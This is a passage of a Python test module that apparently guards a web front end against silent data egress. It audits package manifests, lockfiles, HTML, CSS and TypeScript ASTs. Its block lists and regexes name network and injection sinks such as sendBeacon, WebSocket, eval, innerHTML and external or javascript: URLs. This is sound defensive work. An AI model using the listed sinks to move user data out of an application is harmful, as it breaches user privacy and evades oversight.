"""Closed-positive guard for web/ egress, build, HTML, CSS, and TS/TSX AST boundaries (#2027 PR-B).

Enforces 3_Engineering.md:247 ("Person-data never trains a shared model silently") across four
closed-positive layers on web/:
  1. Closed-positive web/ file inventory + web/package.json (exact keys, semver, scripts) +
     web/vite.config.ts + web/vitest.config.ts + web/tsconfig.json + JSON asset audit.
  2. Strict HTML5 tokenizer (comments, RCDATA, RAWTEXT, duplicate-attribute rejection) over HTML.
  3. Single-pass CSS tokenizer (bad-string rejection, single-pass escapes, Values 4 url/image-set).
  4. Real TypeScript compiler AST + binder audit (via web/node_modules/typescript) over all
     shipped web/src/**/*.{ts,tsx,js,mjs,cjs,jsx,mts,cts} and the 4 audited harness/fixture files.

Fictional data only (@example.edu, @example.org). Zero product edits, zero migrations.
"""
from html import unescape as html_unescape
import json, pathlib, re, shutil, subprocess, unittest

REPO = pathlib.Path(__file__).resolve().parents[3]
WEB, WEB_SRC = REPO / "web", REPO / "web" / "src"

ALLOWED_PKG_KEYS = frozenset({"name", "private", "version", "type", "scripts", "dependencies", "devDependencies"})
ALLOWED_LOCK_TOP_KEYS = frozenset({"name", "version", "lockfileVersion", "requires", "packages"})
ALLOWED_LOCK_ROOT_KEYS = frozenset({"name", "version", "dependencies", "devDependencies"})
ALLOWED_LOCK_INSTALL_SCRIPTS = frozenset({"node_modules/fsevents"})
ALLOWED_TSCONFIG_KEYS = frozenset({"compilerOptions", "include"})
ALLOWED_TSCONFIG_OPTIONS = frozenset({
    "target", "lib", "module", "moduleResolution", "jsx", "strict",
    "noUnusedLocals", "noUnusedParameters", "noEmit", "skipLibCheck",
})
ALLOWED_WEB_DEPENDENCIES = frozenset({"@tanstack/react-router", "react", "react-dom"})
ALLOWED_WEB_DEV_DEPENDENCIES = frozenset({
    "@testing-library/dom", "@testing-library/react", "@types/react", "@types/react-dom",
    "@vitejs/plugin-react", "axe-core", "dom-accessibility-api", "jsdom", "typescript", "vite", "vitest",
})
ALLOWED_WEB_SCRIPTS = {"dev": "vite", "build": "tsc -b && vite build", "preview": "vite preview", "test": "vitest run --reporter=verbose"}
STRICT_SEMVER_RE = re.compile(r"\A\^?[0-9]+\.[0-9]+\.[0-9]+\Z")
LOCK_RESOLVED_RE = re.compile(r"\Ahttps://registry\.npmjs\.org/[A-Za-z0-9@._/\-]+\.tgz\Z")
LOCK_INTEGRITY_RE = re.compile(r"\A(?:sha512|sha384|sha256)-[A-Za-z0-9+/]+=*\Z")
LOCK_TELEMETRY_RE = re.compile(
    r"(?:sentry|posthog|segment|datadog|mixpanel|amplitude|bugsnag|rollbar|logrocket|fullstory|hotjar|heap|intercom|pendo|gtag|google-analytics|plausible|fathom|umami|telemetry|analytics)",
    re.I,
)
TSCONFIG_LIB_RE = re.compile(r"\A(?:ES[0-9]{4}|ESNext|DOM|DOM\.Iterable)\Z")
AUDITED_HARNESS_FILES = frozenset({
    "web/src/FrontDoor.fixture.tsx", "web/src/a11y.server.fixture.ts",
    "web/src/a11y.browser.scan.ts", "web/src/a11y.chromium.mjs",
})
ALLOWED_WEB_TOP_FILES = frozenset({
    "web/.gitignore", "web/index.html", "web/package.json", "web/package-lock.json",
    "web/tsconfig.json", "web/tsconfig.tsbuildinfo", "web/vite.config.ts", "web/vitest.config.ts",
})
ALLOWED_STATIC_JSON_FILES = frozenset({"web/src/review_response_words.json"})
ALLOWED_SHIPPED_EXTERNAL_IMPORTS = frozenset({"@tanstack/react-router", "react", "react-dom/client"})
ALLOWED_NON_ID_JSX_TAGS = frozenset({
    "React.StrictMode", "StandingSafetyPresence.Provider",
    "SessionEnds.Provider", "Drafts.Provider", "HoldNamed.Provider",
})
ALLOWED_CREATE_ELEMENT_TAGS = frozenset({"SeatMemoryContext.Provider"})
SKIP_DIRS = frozenset({"node_modules", "dist", ".cache"})
TS_SUFFIXES = (".ts", ".tsx", ".js", ".mjs", ".cjs", ".jsx", ".mts", ".cts")

_BANNED_HTML_TAGS = frozenset({
    "iframe", "object", "embed", "base", "applet", "portal", "frame", "frameset",
    "svg", "math", "xmp", "noembed", "noframes",
})
_RCDATA_TAGS = frozenset({"title", "textarea"})
_RAWTEXT_TAGS = frozenset({"script", "style"})
_BANNED_HTML_ATTRS = frozenset({"attributionsrc", "browsingtopics"})
_URL_HTML_ATTRS = frozenset({
    "src", "href", "action", "formaction", "poster", "data", "cite", "background",
    "xlink:href", "manifest", "codebase", "archive", "longdesc", "usemap", "profile",
})
_SRCSET_HTML_ATTRS = frozenset({"srcset", "imagesrcset"})
_ASCII_WS = " \t\n\r\f"
_EXT_URL_RE = re.compile(r"(?:https?|wss?|ftp|file)://|(?:^|[\s\"'(=,;])(?://|/\\|\\\\)|(?:javascript|vbscript|data)\s*:", re.I)
_TEL_RE = re.compile(r"\Atel:[0-9+\-]+\Z", re.I)
_TAG_NAME_RE, _WS_SLASH_RE, _WS_RE = re.compile(r"[A-Za-z][A-Za-z0-9_:-]*"), re.compile(r"[ \t\n\r\f/]*"), re.compile(r"[ \t\n\r\f]*")
_ATTR_NAME_RE, _UNQUOTED_VAL_RE = re.compile(r"[^ \t\n\r\f=/>\"']+"), re.compile(r"[^ \t\n\r\f>]*")
_HEX_RE = re.compile(r"[0-9a-fA-F]{1,6}")


def _no_duplicate_keys(pairs: list[tuple[str, object]]) -> dict[str, object]:
    obj: dict[str, object] = {}
    for k, v in pairs:
        if k in obj:
            raise ValueError(f"duplicate JSON key {k!r}")
        obj[k] = v
    return obj


def _strict_json_loads(raw: str) -> object:
    return json.loads(raw, object_pairs_hook=_no_duplicate_keys)


def _normalize_url(raw: str) -> str:
    return re.sub(r"^ +| +$", "", re.sub(r"[\x00-\x1f]+", "", html_unescape(raw)))


def audit_web_inventory(rel_paths: list[str]) -> list[str]:
    findings: list[str] = []
    for rel in sorted(rel_paths):
        if rel in ALLOWED_WEB_TOP_FILES or rel in ALLOWED_STATIC_JSON_FILES:
            continue
        if rel.startswith("web/src/"):
            name = rel.rsplit("/", 1)[-1]
            if name.endswith(TS_SUFFIXES) or name.endswith(".css") or name.endswith(".test.json"):
                continue
        findings.append(f"{rel}: unaudited file under web/")
    return findings


def audit_package_json(text: str, rel: str = "web/package.json") -> list[str]:
    try:
        data = _strict_json_loads(text)
    except ValueError as exc:
        return [f"{rel}: invalid JSON: {exc}"]
    if not isinstance(data, dict):
        return [f"{rel}: package.json root must be an object"]
    findings: list[str] = []
    extra_keys = sorted(frozenset(data) - ALLOWED_PKG_KEYS)
    if extra_keys:
        findings.append(f"{rel}: unapproved top-level keys {extra_keys}")
    for field, allowed in (("dependencies", ALLOWED_WEB_DEPENDENCIES), ("devDependencies", ALLOWED_WEB_DEV_DEPENDENCIES)):
        block = data.get(field)
        if not isinstance(block, dict) or frozenset(block) != allowed:
            findings.append(f"{rel}: {field} must match {sorted(allowed)}")
        else:
            for pkg, spec in sorted(block.items()):
                if not isinstance(spec, str) or not STRICT_SEMVER_RE.fullmatch(spec):
                    findings.append(f"{rel}: {field}.{pkg} must be strict semver, got {spec!r}")
    if data.get("scripts") != ALLOWED_WEB_SCRIPTS:
        findings.append(f"{rel}: scripts must match {ALLOWED_WEB_SCRIPTS!r}")
    return findings


def audit_package_lock_json(lock_text: str, pkg_text: str, rel: str = "web/package-lock.json") -> list[str]:
    try:
        lock = _strict_json_loads(lock_text)
        pkg = _strict_json_loads(pkg_text)
    except ValueError as exc:
        return [f"{rel}: invalid JSON: {exc}"]
    if not isinstance(lock, dict) or not isinstance(pkg, dict):
        return [f"{rel}: lockfile and package.json must be JSON objects"]
    findings: list[str] = []
    extra_keys = sorted(frozenset(lock) - ALLOWED_LOCK_TOP_KEYS)
    if extra_keys:
        findings.append(f"{rel}: unapproved top-level keys {extra_keys}")
    if lock.get("lockfileVersion") != 3:
        findings.append(f"{rel}: lockfileVersion must be 3")
    pkgs = lock.get("packages")
    if not isinstance(pkgs, dict) or "" not in pkgs or not isinstance(pkgs[""], dict):
        return findings + [f"{rel}: missing root packages[''] entry"]
    root = pkgs[""]
    extra_root_keys = sorted(frozenset(root) - ALLOWED_LOCK_ROOT_KEYS)
    if extra_root_keys:
        findings.append(f"{rel}: unapproved root packages[''] keys {extra_root_keys}")
    for field in ("dependencies", "devDependencies"):
        if root.get(field) != pkg.get(field):
            findings.append(f"{rel}: root packages[''].{field} does not match package.json")
    for key, entry in sorted(pkgs.items()):
        if key == "":
            continue
        if not isinstance(entry, dict) or not key.startswith("node_modules/") or ".." in key:
            findings.append(f"{rel}: invalid package entry {key!r}")
            continue
        if entry.get("link"):
            findings.append(f"{rel}: linked workspace/local entry forbidden: {key!r}")
        if LOCK_TELEMETRY_RE.search(key):
            findings.append(f"{rel}: forbidden telemetry/analytics package {key!r}")
        pkg_name = key.rsplit("node_modules/", 1)[-1]
        base = pkg_name.rsplit("/", 1)[-1]
        ver = entry.get("version")
        resolved = entry.get("resolved")
        expected_resolved = f"https://registry.npmjs.org/{pkg_name}/-/{base}-{ver}.tgz" if isinstance(ver, str) and ver else ""
        if not isinstance(resolved, str) or not expected_resolved or resolved != expected_resolved or not LOCK_RESOLVED_RE.fullmatch(resolved) or ".." in resolved:
            findings.append(f"{rel}: {key} resolved must exactly match {expected_resolved!r}, got {resolved!r}")
        elif LOCK_TELEMETRY_RE.search(resolved):
            findings.append(f"{rel}: forbidden telemetry/analytics resolved URL on {key!r}")
        integrity = entry.get("integrity")
        if not isinstance(integrity, str) or not LOCK_INTEGRITY_RE.fullmatch(integrity):
            findings.append(f"{rel}: {key} missing valid SRI integrity")
        if entry.get("hasInstallScript") and key not in ALLOWED_LOCK_INSTALL_SCRIPTS:
            findings.append(f"{rel}: unapproved hasInstallScript on {key!r}")
    return findings


def audit_tsconfig_json(text: str, rel: str = "web/tsconfig.json") -> list[str]:
    try:
        data = _strict_json_loads(text)
    except ValueError as exc:
        return [f"{rel}: invalid JSON: {exc}"]
    if not isinstance(data, dict) or frozenset(data) != ALLOWED_TSCONFIG_KEYS:
        return [f"{rel}: tsconfig top-level keys must be {sorted(ALLOWED_TSCONFIG_KEYS)}"]
    findings: list[str] = []
    if data.get("include") != ["src"]:
        findings.append(f"{rel}: tsconfig include must be ['src']")
    opts = data.get("compilerOptions")
    if not isinstance(opts, dict):
        return findings + [f"{rel}: compilerOptions must be an object"]
    extra_opts = sorted(frozenset(opts) - ALLOWED_TSCONFIG_OPTIONS)
    if extra_opts:
        findings.append(f"{rel}: unapproved compilerOptions {extra_opts}")
    if opts.get("jsx") != "react-jsx":
        findings.append(f"{rel}: compilerOptions.jsx must be 'react-jsx'")
    if opts.get("noEmit") is not True:
        findings.append(f"{rel}: compilerOptions.noEmit must be true")
    if opts.get("moduleResolution") != "bundler":
        findings.append(f"{rel}: compilerOptions.moduleResolution must be 'bundler'")
    lib = opts.get("lib")
    if not isinstance(lib, list) or not lib or not all(isinstance(x, str) and TSCONFIG_LIB_RE.fullmatch(x) for x in lib):
        findings.append(f"{rel}: compilerOptions.lib must hold only standard ES*/DOM entries")
    findings.extend(audit_json_asset(text, rel))
    return findings


def audit_json_asset(text: str, rel: str) -> list[str]:
    try:
        data = _strict_json_loads(text)
    except ValueError as exc:
        return [f"{rel}: invalid JSON: {exc}"]
    findings: list[str] = []

    def _walk(v: object) -> None:
        if isinstance(v, dict):
            for k, val in v.items():
                _walk(k); _walk(val)
        elif isinstance(v, list):
            for item in v:
                _walk(item)
        elif isinstance(v, str) and _EXT_URL_RE.search(_normalize_url(v)):
            findings.append(f"{rel}: external URL in JSON asset")

    _walk(data)
    return findings


def _is_safe_html_url(raw: str) -> bool:
    u = _normalize_url(raw)
    if u == "" or u.startswith("#") or _TEL_RE.fullmatch(u):
        return True
    return not u.startswith(("//", "/\\", "\\")) and ("://" not in u if u.startswith("/") else ":" not in u)


def _is_safe_css_url(raw: str) -> bool:
    u = re.sub(r"^ +| +$", "", re.sub(r"[\x00-\x1f]+", "", raw))
    if u == "" or u.startswith("#"):
        return True
    return "//" not in u and "/\\" not in u and "\\" not in u and ":" not in u


def _read_css_escape(text: str, i: int) -> tuple[str, int]:
    n = len(text)
    if i >= n:
        return "\ufffd", i
    m = _HEX_RE.match(text, i)
    if m is not None:
        cp, j = int(m.group(0), 16), m.end()
        if j < n and text.startswith("\r\n", j):
            j += 2
        elif j < n and text[j] in _ASCII_WS:
            j += 1
        return (chr(cp) if 0 < cp <= 0x10FFFF else "\ufffd"), j
    return text[i], i + 1


def _tokenize_css(text: str) -> tuple[list[tuple[str, str]], str | None]:
    toks: list[tuple[str, str]] = []
    i, n = 0, len(text)
    while i < n:
        ch = text[i]
        if ch in _ASCII_WS:
            while i < n and text[i] in _ASCII_WS:
                i += 1
            toks.append(("WS", " "))
        elif text.startswith("/*", i):
            end = text.find("*/", i + 2)
            if end < 0:
                return [], "unterminated CSS comment"
            toks.append(("WS", " "))
            i = end + 2
        elif ch in ("'", '"'):
            q, buf, i = ch, [], i + 1
            closed = False
            while i < n:
                c = text[i]
                if c == q:
                    i, closed = i + 1, True; break
                if c in "\n\r\f":
                    return [], "unescaped newline in CSS string (<bad-string-token>)"
                if c == "\\":
                    i += 1
                    if i >= n:
                        return [], "unterminated CSS string escape"
                    if text.startswith("\r\n", i):
                        i += 2
                    elif text[i] in "\n\r\f":
                        i += 1
                    else:
                        dec, i = _read_css_escape(text, i)
                        buf.append(dec)
                else:
                    buf.append(c); i += 1
            if not closed:
                return [], "unterminated CSS string"
            toks.append(("STR", "".join(buf)))
        elif ch == "@":
            i += 1
            buf = []
            while i < n and (text[i].isalnum() or text[i] in "-_\\" or ord(text[i]) >= 0x80):
                if text[i] == "\\":
                    dec, i = _read_css_escape(text, i + 1); buf.append(dec)
                else:
                    buf.append(text[i]); i += 1
            toks.append(("AT", "".join(buf)))
        elif ch.isalpha() or ch in "_-\\" or ord(ch) >= 0x80:
            buf = []
            while i < n and (text[i].isalnum() or text[i] in "-_\\" or ord(text[i]) >= 0x80):
                if text[i] == "\\":
                    dec, i = _read_css_escape(text, i + 1); buf.append(dec)
                else:
                    buf.append(text[i]); i += 1
            toks.append(("IDENT", "".join(buf)))
        elif ch in "(),;":
            toks.append((ch, ch)); i += 1
        else:
            toks.append(("OTHER", ch)); i += 1
    return toks, None


def _collect_paren_tokens(toks: list[tuple[str, str]], lparen_idx: int) -> tuple[list[tuple[str, str]], int] | None:
    depth, j, inner = 1, lparen_idx + 1, []
    while j < len(toks) and depth > 0:
        k, v = toks[j]
        if k == "(":
            depth += 1
        elif k == ")":
            depth -= 1
            if depth == 0:
                return inner, j + 1
        inner.append((k, v)); j += 1
    return None


def audit_css(text: str, rel: str) -> list[str]:
    toks, err = _tokenize_css(text)
    if err is not None:
        return [f"{rel}: {err}"]
    findings: list[str] = []
    n = len(toks)
    for i, (kind, val) in enumerate(toks):
        if kind == "STR" and _EXT_URL_RE.search(re.sub(r"^ +| +$", "", re.sub(r"[\x00-\x1f]+", "", val))):
            findings.append(f"{rel}: external URL in CSS string")
        elif kind == "AT" and val.lower() == "import":
            j = i + 1
            while j < n and toks[j][0] == "WS":
                j += 1
            if j >= n:
                findings.append(f"{rel}: unreadable @import directive")
            elif toks[j][0] == "STR":
                if not _is_safe_css_url(toks[j][1]):
                    findings.append(f"{rel}: forbidden @import target")
            elif toks[j][0] == "IDENT" and toks[j][1].lower() in ("url", "src"):
                k = j + 1
                while k < n and toks[k][0] == "WS":
                    k += 1
                if k >= n or toks[k][0] != "(":
                    findings.append(f"{rel}: unreadable @import url()")
            else:
                findings.append(f"{rel}: unreadable @import directive")
        elif kind == "IDENT" and val.lower() in ("url", "src", "image-set"):
            j = i + 1
            while j < n and toks[j][0] == "WS":
                j += 1
            if j < n and toks[j][0] == "(":
                fn = val.lower()
                collected = _collect_paren_tokens(toks, j)
                if collected is None:
                    findings.append(f"{rel}: unterminated {fn}()")
                    continue
                inner, _ = collected
                non_ws = [(k, v) for k, v in inner if k != "WS"]
                if fn in ("url", "src"):
                    if any(k == "STR" and not _is_safe_css_url(v) for k, v in non_ws):
                        findings.append(f"{rel}: forbidden {fn}() string target")
                    if not non_ws or non_ws[0][0] != "STR":
                        raw_head = "".join(v for k, v in inner if k != "WS")
                        if not _is_safe_css_url(raw_head):
                            findings.append(f"{rel}: forbidden {fn}() target")
                elif any(k == "STR" and not _is_safe_css_url(v) for k, v in non_ws):
                    findings.append(f"{rel}: forbidden image-set() target")
    joined = "".join(v for k, v in toks if k != "STR")
    if re.search(r"(?:https?|wss?|ftp|file)://", joined, re.I):
        findings.append(f"{rel}: external URL scheme found in CSS")
    return findings


def _check_html_attr(rel: str, tag: str, aname: str, aval: str, findings: list[str]) -> None:
    if aname in _BANNED_HTML_ATTRS:
        findings.append(f"{rel}: banned egress attribute {aname!r} on <{tag}>")
    elif aname.startswith("on"):
        findings.append(f"{rel}: inline event attribute {aname!r} on <{tag}>")
    elif aname == "style":
        findings.extend(audit_css(html_unescape(aval), f"{rel}:<{tag} style>"))
    elif aname in _URL_HTML_ATTRS and not _is_safe_html_url(aval):
        findings.append(f"{rel}: forbidden URL in <{tag} {aname}>")
    elif aname in _SRCSET_HTML_ATTRS and any(not _is_safe_html_url(p.split()[0]) for p in html_unescape(aval).split(",") if p.split()):
        findings.append(f"{rel}: forbidden URL in <{tag} {aname}>")
    elif aname == "ping" and any(not _is_safe_html_url(u) for u in html_unescape(aval).split()):
        findings.append(f"{rel}: forbidden URL in <{tag} ping>")


def audit_html(text: str, rel: str) -> list[str]:
    findings, i, n = [], 0, len(text)
    while i < n:
        lt = text.find("<", i)
        if lt < 0:
            break
        if text.startswith("<!--", lt):
            if text.startswith(("<!-->", "<!--->"), lt):
                findings.append(f"{rel}: abrupt HTML comment closing")
                i = text.find(">", lt + 4) + 1; continue
            end_std, end_bang = text.find("-->", lt + 4), text.find("--!>", lt + 4)
            if end_bang >= 0 and (end_std < 0 or end_bang < end_std):
                findings.append(f"{rel}: non-canonical HTML comment ending --!>")
                i = end_bang + 4; continue
            if end_std < 0:
                return findings + [f"{rel}: unterminated HTML comment"]
            if "<" in text[lt + 4:end_std]:
                findings.append(f"{rel}: suspicious '<' inside HTML comment")
            i = end_std + 3; continue
        if text.startswith(("<!", "<?", "</"), lt):
            end = text.find(">", lt + 2)
            if end < 0:
                return findings + [f"{rel}: unterminated HTML tag/declaration"]
            i = end + 1; continue
        tm = _TAG_NAME_RE.match(text, lt + 1)
        if tm is None:
            i = lt + 1; continue
        tag, j, seen, attrs, closed = tm.group(0).lower(), tm.end(), set(), {}, False
        if tag in _BANNED_HTML_TAGS:
            findings.append(f"{rel}: banned HTML element <{tag}>")
        while j < n:
            j = _WS_SLASH_RE.match(text, j).end()
            if j < n and text[j] == ">":
                j, closed = j + 1, True; break
            am = _ATTR_NAME_RE.match(text, j)
            if am is None:
                findings.append(f"{rel}: malformed attribute in <{tag}>"); j += 1; continue
            aname, aval, j = am.group(0).lower(), "", _WS_RE.match(text, am.end()).end()
            if j < n and text[j] == "=":
                j = _WS_RE.match(text, j + 1).end()
                if j < n and text[j] in ("'", '"'):
                    eq = text.find(text[j], j + 1)
                    if eq < 0:
                        return findings + [f"{rel}: unterminated attribute {aname!r} in <{tag}>"]
                    aval, j = text[j + 1:eq], eq + 1
                else:
                    vm = _UNQUOTED_VAL_RE.match(text, j); aval, j = vm.group(0), vm.end()
            if aname in seen:
                findings.append(f"{rel}: duplicate attribute {aname!r} on <{tag}>")
            seen.add(aname); attrs[aname] = aval
            _check_html_attr(rel, tag, aname, aval, findings)
        if not closed:
            return findings + [f"{rel}: unterminated start tag <{tag}>"]
        if tag == "meta":
            heq = _normalize_url(attrs.get("http-equiv", "")).lower()
            if heq in ("refresh", "location", "set-cookie"):
                findings.append(f"{rel}: forbidden <meta http-equiv={heq!r}>")
            mc_raw = html_unescape(attrs.get("content", ""))
            mc_norm = _normalize_url(mc_raw)
            if _EXT_URL_RE.search(mc_raw) or _EXT_URL_RE.search(mc_norm) or "/\\" in mc_norm or "\\\\" in mc_norm:
                findings.append(f"{rel}: external URL in <meta content>")
        if tag in _RCDATA_TAGS or tag in _RAWTEXT_TAGS:
            cm = re.search(rf"</{tag}(?=[ \t\n\r\f/>])", text[j:], re.I)
            if cm is None:
                return findings + [f"{rel}: unterminated <{tag}> element"]
            end_gt = text.find(">", j + cm.end())
            if end_gt < 0:
                return findings + [f"{rel}: unterminated </{tag}> closing tag"]
            close_tail = text[j + cm.end():end_gt]
            if any(ch not in _ASCII_WS for ch in close_tail):
                findings.append(f"{rel}: non-canonical closing tag </{tag}{close_tail}>")
            body = text[j:j + cm.start()]
            if tag == "script":
                if any(ch not in _ASCII_WS for ch in body):
                    findings.append(f"{rel}: inline <script> body is forbidden")
                if "src" in attrs and not _normalize_url(attrs["src"]).startswith("/"):
                    findings.append(f"{rel}: <script src> must be a root-relative path")
            elif tag == "style":
                findings.extend(audit_css(body, f"{rel}:<style>"))
            i = end_gt + 1
        else:
            i = j
    return findings


_TS_AUDIT_JS = r"""
const fs = require('node:fs'), path = require('node:path'), ts = require('./node_modules/typescript')
const P = JSON.parse(fs.readFileSync(0, 'utf8')), C = P.config
const HARNESS = new Set(C.harnessFiles), EXT_IMP = new Set(C.allowedShippedExternalImports)
const OK_JSX = new Set(C.allowedNonIdJsxTags), OK_CE = new Set(C.allowedCreateElementTags)
const BAN_IDS = new Set(['WebSocket','XMLHttpRequest','sendBeacon','eval','Function','globalThis','importScripts',
  'RTCPeerConnection','WebTransport','Worker','SharedWorker','fromCharCode','fromCodePoint','atob','Reflect',
  'Audio','FontFace','CSSStyleSheet','open','DOMParser','setHTMLUnsafe','parseHTMLUnsafe'])
const BAN_PROPS = new Set(['constructor','__proto__','sendBeacon','innerHTML','outerHTML','insertAdjacentHTML','srcdoc','srcDoc',
  'dangerouslySetInnerHTML','serviceWorker','setAttribute','setAttributeNS','setAttributeNode','setAttributeNodeNS',
  'createAttribute','createAttributeNS','setProperty',
  'createElement','createElementNS','write','writeln','open','assign','cssText','createContextualFragment','replaceSync',
  'defaultView','contentWindow','contentDocument','backgroundImage','background','style',
  'DOMParser','setHTMLUnsafe','parseHTMLUnsafe','getOwnPropertyDescriptor','getOwnPropertyDescriptors',
  'getPrototypeOf','defineProperty','defineProperties','setPrototypeOf',
  'attributionSrc','attributionsrc','browsingTopics','browsingtopics'])
const BAN_WRITE_PROPS = new Set(['src','href','action','formAction','poster','srcset','srcSet','ping',
  'hostname','host','protocol','port','location','cite','data','imageSrcSet','imagesrcset',
  'attributionSrc','attributionsrc','srcDoc','srcdoc','browsingTopics','browsingtopics'])
const BAN_JSX = new Set(['script','iframe','object','embed','base','applet','portal','link','meta','style','svg','math'])
const BAN_CE_LIT = new Set([...BAN_JSX,'form','img','audio','video','source'])
const BAN_KEYS = new Set([...BAN_IDS,...BAN_PROPS,'fetch','EventSource','Request','setTimeout','setInterval',
  'cloneElement','replace','opener','location','href','src','action','formAction','poster','srcset','srcSet',
  'ping','hostname','host','protocol','port','imageSrcSet','imagesrcset'])
const GLOBAL_HOSTS = new Set(['window','self','top','parent','frames','opener','document','navigator','location'])
const ALLOWED_WIN_METHODS = new Set(['addEventListener','removeEventListener'])
const ALLOWED_LOC_READS = new Set(['search','pathname','hash','origin'])
const ALLOWED_DOC_PROPS = new Set(['addEventListener','removeEventListener','getElementById','activeElement','body','visibilityState'])
const URL_JSX_ATTRS = new Set(['src','href','action','formaction','poster','srcset','ping','cite','data','imagesrcset',
  'xlinkhref','xlink:href','background','manifest','codebase','archive','longdesc','usemap','profile'])
const BAN_JSX_ATTRS = new Set(['dangerouslysetinnerhtml','style','srcdoc','attributionsrc','browsingtopics'])
const HARNESS_BROWSER_IMPORTS = new Set(['react','react-dom/client','@testing-library/react','@tanstack/react-router','vitest','axe-core','dom-accessibility-api','jsdom'])
const HARNESS_CHROMIUM_IMPORTS = new Set(['node:crypto','node:child_process','node:fs','node:fs/promises','node:os','node:path','node:string_decoder','node:url','node:timers/promises'])
const HARNESS_ALLOWED_DYN_IMPORTS = new Set(['axe-core','vite'])
const HARNESS_BAN_IDS = new Set(['WebSocket','EventSource','XMLHttpRequest','sendBeacon','eval','Function','importScripts',
  'RTCPeerConnection','WebTransport','Worker','SharedWorker','fromCharCode','fromCodePoint','atob','Reflect',
  'Audio','FontFace','CSSStyleSheet','setHTMLUnsafe','parseHTMLUnsafe'])
const HARNESS_BAN_PROPS = new Set(['constructor','__proto__','sendBeacon','setHTMLUnsafe','parseHTMLUnsafe',
  'getOwnPropertyDescriptor','getOwnPropertyDescriptors','getPrototypeOf','defineProperty','defineProperties','setPrototypeOf',
  'setAttribute','setAttributeNS','setAttributeNode','setAttributeNodeNS','createAttribute','createAttributeNS',
  'setProperty','createContextualFragment','replaceSync',
  'getBuiltinModule','mainModule','binding','_linkedBinding','dlopen','open','assign','fetch'])
const HARNESS_HOSTS = new Set(['globalThis','window','self','top','parent','frames','opener','document','navigator','location','process','Function','Object','Reflect'])
const EXT_URL = /(?:https?|wss?|ftp|file):\/\/|^(?:\/\/|\/\\|\\\\)|(?:^|\s)(?:javascript|vbscript|data)\s*:/i
const LOOP_URL = /^(?:https?|wss?):\/\/(?:127\.0\.0\.1|localhost|\[::1\])(?::\d+)?(?:[/?#]|$)/i
const TEL_RE = /^tel:[0-9+\-]+$/i
const CDP_WILD = new Set(['http://*','https://*','ws://*','wss://*'])
const normUrl = s => s.replace(/[\x00-\x1f]+/g, '').replace(/^ +| +$/g, '')
const hasExtUrl = s => EXT_URL.test(normUrl(s))
const isStrictLoopback = s => s === normUrl(s) && LOOP_URL.test(s)
const kindFor = f => f.endsWith('.tsx') ? ts.ScriptKind.TSX : f.endsWith('.jsx') ? ts.ScriptKind.JSX
  : /\.(?:m?js|cjs)$/.test(f) ? ts.ScriptKind.JS : ts.ScriptKind.TS
const unwrap = n => { while (n && (ts.isParenthesizedExpression(n) || ts.isAsExpression(n) || ts.isSatisfiesExpression(n) || ts.isNonNullExpression(n))) n = n.expression; return n }
const cstr = n => { n = unwrap(n); if (!n) return null; if (ts.isStringLiteral(n) || ts.isNoSubstitutionTemplateLiteral(n)) return n.text; if (ts.isBinaryExpression(n) && n.operatorToken.kind === ts.SyntaxKind.PlusToken) { const l = cstr(n.left), r = cstr(n.right); return l !== null && r !== null ? l + r : null } return null }
const foldText = n => { n = unwrap(n); if (!n) return null; if (ts.isStringLiteral(n) || ts.isNoSubstitutionTemplateLiteral(n)) return n.text; if (ts.isTemplateExpression(n)) return n.head.text + n.templateSpans.map(s => 'X' + s.literal.text).join(''); if (ts.isBinaryExpression(n) && n.operatorToken.kind === ts.SyntaxKind.PlusToken) { const l = foldText(n.left), r = foldText(n.right); return l !== null || r !== null ? (l ?? 'X') + (r ?? 'X') : null } return null }
const visit = (n, fn) => { fn(n); ts.forEachChild(n, c => visit(c, fn)) }
const lineOf = (sf, n) => sf.getLineAndCharacterOfPosition(n.getStart(sf)).line + 1
const okApiLit = s => { const u = normUrl(s); return typeof s === 'string' && u.startsWith('/api/') && !u.startsWith('//') && !u.startsWith('/\\') && !EXT_URL.test(u) }
const okHrefLit = s => { const u = normUrl(s); return u === '' || u.startsWith('#') || TEL_RE.test(u) || (u.startsWith('/') && !u.startsWith('//') && !u.startsWith('/\\') && !EXT_URL.test(u)) }
const isExp = n => { for (let c = n; c && !ts.isSourceFile(c); c = c.parent) { if (ts.canHaveModifiers(c) && ts.getModifiers(c)?.some(m => m.kind === ts.SyntaxKind.ExportKeyword)) return true; if (ts.isVariableStatement(c) || ts.isFunctionDeclaration(c) || ts.isClassDeclaration(c)) break } return false }
const bind = (file, text) => {
  const sf = ts.createSourceFile(file, text, ts.ScriptTarget.Latest, true, kindFor(file))
  if (sf.parseDiagnostics?.length) return { error: `${file}: parse error: ${ts.flattenDiagnosticMessageText(sf.parseDiagnostics[0].messageText, ' ')}` }
  const opts = { noLib: true, noResolve: true, allowJs: true }
  return { sf, checker: ts.createProgram([file], opts, { ...ts.createCompilerHost(opts), getSourceFile: n => n === file ? sf : undefined }).getTypeChecker() }
}
const badImport = (from, spec) => {
  const b = path.posix.normalize(path.posix.join(path.posix.dirname(from), spec.split('?')[0].split('#')[0]))
  const stem = b.replace(/\.(?:tsx?|m?js|cjs|jsx|mts|cts)$/i, '')
  return /\.test(?:\.[^/]+)?$/.test(b) || HARNESS.has(b) || ['.ts','.tsx','.js','.mjs','.cjs','.jsx','.mts','.cts'].some(e => HARNESS.has(b + e) || HARNESS.has(stem + e))
}
const isBlockedWildcard = (n, sf) => { const a = n.parent, p = a?.parent, o = p?.parent, c = o?.parent; return ts.isArrayLiteralExpression(a) && ts.isPropertyAssignment(p) && p.name.getText(sf) === 'urls' && ts.isObjectLiteralExpression(o) && ts.isCallExpression(c) && c.arguments[1] === o && cstr(c.arguments[0]) === 'Network.setBlockedURLs' && ts.isIdentifier(c.expression) && c.expression.text === 'session' }
const isAssignOp = k => k >= ts.SyntaxKind.FirstAssignment && k <= ts.SyntaxKind.LastAssignment
const collectLhsSyms = (n, symOf, set) => {
  n = unwrap(n); if (!n) return
  if (ts.isIdentifier(n)) { const s = symOf(n); if (s) set.add(s) }
  else if (ts.isArrayLiteralExpression(n)) n.elements.forEach(e => collectLhsSyms(ts.isSpreadElement(e) ? e.expression : ts.isBinaryExpression(e) ? e.left : e, symOf, set))
  else if (ts.isObjectLiteralExpression(n)) n.properties.forEach(p => {
    if (ts.isShorthandPropertyAssignment(p)) { const s = symOf(p.name); if (s) set.add(s) }
    else if (ts.isPropertyAssignment(p)) collectLhsSyms(ts.isBinaryExpression(p.initializer) ? p.initializer.left : p.initializer, symOf, set)
    else if (ts.isSpreadAssignment(p)) collectLhsSyms(p.expression, symOf, set)
  })
}
const bindingKey = (n, sf) => {
  const pn = n.propertyName ?? n.name
